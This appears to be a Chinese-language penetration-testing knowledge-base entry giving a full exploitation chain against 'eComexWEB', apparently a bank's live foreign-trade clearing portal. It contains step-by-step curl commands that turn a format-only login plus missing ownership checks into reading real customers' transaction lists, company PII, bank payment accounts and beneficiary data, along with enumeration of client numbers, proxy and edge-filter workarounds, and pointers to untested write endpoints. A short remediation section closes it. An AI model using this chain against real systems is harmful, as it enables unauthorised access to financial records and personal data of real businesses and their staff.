# eComexWEB：格式登录 → 按任意真实 Nro Cliente 接管客户外贸清算数据面

> 本条目是 kb 条目 `ecomexweb-login-format-only-anon-session-auth-bypass`（id=1076，登录仅格式校验的原语）的**利用层补充**。
> id=1076 第 5 节所述「未取得客户数据」只对 `solicitudLiquidacionOperacion.action` 的页面壳成立；本文给出真正拿到数据面的完整链。

## 1. 漏洞本质（为什么能拿数据）

1. `login.action` 表单只有 `usuario`（= 客户号 Nro Cliente）、`cuit`、`cuil`，**没有口令字段**；服务端只校验「usuario 纯数字 / cuit、cuil 11 位」，不校验客户是否存在、不校验 CUIT 校验位 → 匿名签发**已认证** JSESSIONID。
2. 该会话的**租户身份直接取自 `usuario`**（不是取自任何已验证凭据）。
3. `consultaSolicitudes.action` 与 `cargaFormulario.action` 只要求「会话存在」，**不校验对象归属**（单据号由请求参数决定，客户范围由会话决定）。

⇒ 攻击者只要枚举出一个真实存在的 Nro Cliente，就以该客户身份读取其全部外贸业务视图。数据是按客户隔离的（负控可证），所以命中即等于接管该客户的数据面。

## 2. 前置条件

- 公网可达 `https://<HOST>/eComexWEB/`（本例位于 F5 BIG-IP ASM 之后，但 `/eComexWEB/*` 本身放行）
- 零账号、零口令、零令牌、零 Cookie
- 一个真实 Nro Cliente（纯数字小整数，可递增枚举）
- 任意 11 位 CUIT/CUIL（不需要校验位正确，也不需要与客户匹配）
- 客户端必须直连：`curl --noproxy '*'`；Python `requests.Session().trust_env=False`

## 3. 复现步骤（全程只读）

### 步骤 1：取匿名 JSESSIONID
```bash
curl -sk --noproxy '*' -c ck.txt -o login.html -w '[%{http_code} %{size_download}]\n' \
  'https://<HOST>/eComexWEB/login.action'
```
判据：`200`，约 1.7KB，`<title>Login</title>`；表单字段只有 `usuario` / `cuit` / `cuil`，
提交钮 `name=action:validarAcceso`，**无 password/PIN/OTP**。

### 步骤 2：以目标客户号「登录」
```bash
curl -sk --noproxy '*' -b ck.txt -c ck.txt -o post.html -w '[%{http_code} %{size_download}]\n' \
  --data 'usuario=<REAL_NRO_CLIENTE>&cuit=20111111112&cuil=20111111112&action%3AvalidarAcceso=Generar+Sesion' \
  'https://<HOST>/eComexWEB/login.action'
```
判据：`200`，约 1158B，`<title>eComex - Consultas</title>`。会话自此已认证。
（无效客户号同样会签发会话，只是后续查不到数据——这正是需要负控的原因。）

### 步骤 3：拉该客户的业务单据列表
```bash
curl -sk --noproxy '*' -b ck.txt -o q_cim.html -w '[%{http_code} %{size_download}]\n' \
  'https://<HOST>/eComexWEB/consultaSolicitudes.action?sigla=CIM&sucursal=100&nroOperacion=10378&action%3AresultadoSolicitudes=Consultar'
```
判据：`200`，KB 级正文，结果表出现多行真实单据（`sigla-sucursal-nroOperacion`、业务类型、金额、经办 usuario）。

参数来源：业务首页/前端 JS 的默认查询表单；`sigla`（如 `CIM` = 信用证）、`sucursal`（3 位）、
`nroOperacion`（5 位）可组合枚举，命中客户的任一分行即可列出其全部申请。

实测回显形态（已脱敏）：8 行记录，含 1 笔信用证开立 + 7 笔进口付款申请，
金额区间约 EUR 1.6 万 ～ 17.7 万，`Usuario` 列显示银行/企业经办人姓名。

### 步骤 4：渲染完整业务表单（PII / 银行账户 / 报关信息）
```bash
ID=$(grep -oE 'numeroSolicitud=[0-9]+' q_cim.html | head -1 | cut -d= -f2)
curl -sk --noproxy '*' -b ck.txt -o carga.html -w '[%{http_code} %{size_download}]\n' \
  --data "numeroSolicitud=$ID" 'https://<HOST>/eComexWEB/cargaFormulario.action'
```
判据：`200`，数十 KB 完整表单，字段族包括：

| 字段族 | 泄露内容 |
|---|---|
| `cliente_nombre` / `cliente_direccion` / `registro_importador` | 企业法定名称、注册地址、CUIT（进口商登记号） |
| `formulario_contacto` / `_email` / `_telefono` | 经办联系人姓名、企业邮箱、手机号 |
| `cuenta` / 账户字段 | 该企业在银行的付款账号（含币种） |
| `benef_nombre` 等 | 境外受益人/供货商名称 |
| 报关/税务字段 | 进口申报号、报关行、税号等清算必需项 |

`numeroSolicitud` 取自步骤 3 结果表，逐条可渲染；列表页与表单页均会返回
`updateFormulario.action` / `duplicaFormulario.action` 的写面链接（**本轮未执行**）。

### 步骤 5：负控（必做）
用新的 cookie jar，改 `usuario=999999999`（或 `1`）重复步骤 2→3：
```bash
# 期望：同一条 consultaSolicitudes 查询返回 0 行（正文明显更小）
```
判据：真实客户号 → 多行；不存在的号码 → 0 行。说明数据**按会话客户号隔离**，
`usuario` 即租户键，而不是公共/演示数据。

## 4. 判据速查

| 观察 | 结论 |
|---|---|
| 登录表单无 password 字段 | 口令面为空（格式校验即签发会话） |
| 任意数字 usuario + 任意 11 位 cuit/cuil → `eComex - Consultas` | 会话已认证 |
| `consultaSolicitudes` 返回多行真实单据 | 数据面可达，且属于该客户号 |
| `cargaFormulario` 返回完整表单 + PII/账户 | 业务对象无归属校验，任意单据号可读 |
| 同一查询换不存在客户号 → 0 行 | 数据按客户隔离，命中即接管（关键判据） |
| 无会话打业务 action → 33B `Acceso No Autorizado` | 放行确由格式登录会话造成 |

## 5. 常见失败原因

- 登录后仍是 `<title>Login</title>`：`usuario` 含非数字字符，或 `cuil` 不是 11 位
- 查询 0 行：客户号不存在，或该客户在该 `sucursal` 无业务 → 换 `sigla`/`sucursal`/换客户号
- `403` 或固定长度的拦截页：被前置边缘（F5 ASM）拦，不是应用不存在，先解决边缘
- 假 `200`/假 `404`：忘加 `--noproxy '*'`（或 Python 未 `trust_env=False`）
- `400/500`：action 参数名写错（应为 `action%3AresultadoSolicitudes` / `action%3AvalidarAcceso`），或漏了必填的 `sigla/sucursal/nroOperacion`

## 6. 影响与处置建议

**影响**：任意匿名者只需枚举一个真实 Nro Cliente，即可完整读取该企业的外贸清算业务列表、
每笔业务的报关/付款表单、企业 PII、银行付款账号与境外受益人；同时暴露
`updateFormulario` / `duplicaFormulario` 写面，存在篡改/伪造业务申请的风险。

**修复**：
1. 登录必须校验真实凭据（口令 / 客户端证书 / 双因素），禁止仅凭标识字段签发会话；
2. `consultaSolicitudes` / `cargaFormulario` / `updateFormulario` / `duplicaFormulario`
   必须校验会话与客户/单据的归属（服务端从会话取客户号，不信任请求参数）；
3. 对 Nro Cliente 枚举做速率限制与告警；清理遗留 Struts2 应用或前置强认证。

## 7. 相关条目

- `ecomexweb-login-format-only-anon-session-auth-bypass`（id=1076）：登录仅格式校验的原语与本条的前置验证
- OBE 企业网银 `comex-pagos-anticipados` BFF 完全缺失鉴权（id=1070）：同一业务域的另一套应用，可并列作为攻击面